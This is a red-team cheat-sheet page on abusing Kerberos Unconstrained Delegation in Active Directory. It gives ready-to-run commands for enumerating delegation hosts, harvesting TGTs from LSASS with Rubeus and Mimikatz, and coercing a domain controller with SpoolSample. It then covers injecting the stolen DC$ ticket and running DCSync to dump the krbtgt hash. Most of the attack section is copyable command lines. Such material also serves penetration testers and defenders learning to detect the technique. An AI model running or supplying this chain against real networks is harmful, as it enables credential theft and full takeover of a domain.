# Unconstrained Delegation (UD)

When a user authenticates via Kerberos to a service with **Unconstrained Delegation** (`TRUSTED_FOR_DELEGATION`), the KDC embeds the user's **TGT** inside the TGS. The server caches that TGT in LSASS so it can impersonate the user to *any* service.

---

## Prerequisites
- Local Admin / `SYSTEM` on a computer configured with Unconstrained Delegation (excluding DCs, which have it by default).
- A privileged user (or DC machine account via [Coercion](../initial-access/coercion.md)) authenticates to the host.
- Target user is **not** in `Protected Users` and does not have `Account is sensitive and cannot be delegated`.

---

## 1. Enumerate

{% tabs %}
{% tab title="Windows (PowerView / AD)" %}
```powershell
Get-DomainComputer -Unconstrained | Select-Object samaccountname, dnshostname
Get-DomainUser -Unconstrained | Select-Object samaccountname
Get-ADComputer -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=524288)" -Properties DNSHostName
```
{% endtab %}
{% tab title="Linux (NetExec / ldapsearch)" %}
```bash
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --trusted-for-delegation
```
{% endtab %}
{% endtabs %}

---

## 2. Harvest TGTs & Coerce DC

1. Start monitoring LSASS for incoming TGTs on the compromised UD host:

{% tabs %}
{% tab title="Windows (Rubeus / Mimikatz)" %}
```cmd
# Monitor for DC$ or Admin TGTs every 5 seconds
Rubeus.exe monitor /interval:5 /nowrap
Rubeus.exe monitor /interval:5 /targetuser:<DC_NAME>$ /nowrap

# Or dump existing TGTs from LSASS
Rubeus.exe dump /service:krbtgt /nowrap
```
```text
# Mimikatz alternative
sekurlsa::tickets /export
```
{% endtab %}
{% tab title="Linux (krbrelayx)" %}
```bash
# If you control a computer account with UD (or DNS + SPN), listen with krbrelayx
sudo krbrelayx.py -aesKey <UD_MACHINE_AES256>
```
{% endtab %}
{% endtabs %}

2. Coerce a Domain Controller to authenticate to the UD host's **FQDN** (e.g., via PrinterBug / PetitPotam):
   ```cmd
   SpoolSample.exe <DC> <UD_HOST_FQDN>
   ```
3. Inject the captured `DC$` TGT (`Rubeus.exe ptt /ticket:<BASE64>`) and run **DCSync**!

{% hint style="success" %}
A captured `DC$` TGT has replication privileges (`DS-Replication-Get-Changes-All`), allowing immediate `lsadump::dcsync` for `krbtgt`.
{% endhint %}

